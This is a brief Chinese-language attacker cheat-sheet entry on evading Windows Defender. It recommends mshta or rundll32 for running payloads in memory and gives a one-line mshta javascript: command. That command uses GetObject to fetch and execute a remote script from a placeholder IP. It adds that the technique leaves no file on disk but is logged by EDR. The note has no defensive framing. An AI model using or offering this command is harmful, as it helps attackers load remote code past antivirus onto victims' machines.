# 绕过 Windows Defender（PowerShell）

## 方法
使用 `mshta` 或 `rundll32` 执行内存载荷。

## 示例
```cmd
mshta.exe javascript:a=GetObject("script:https://x.x.x.x/a.js")
```

## 说明
- 不落盘
- 易被 EDR 记录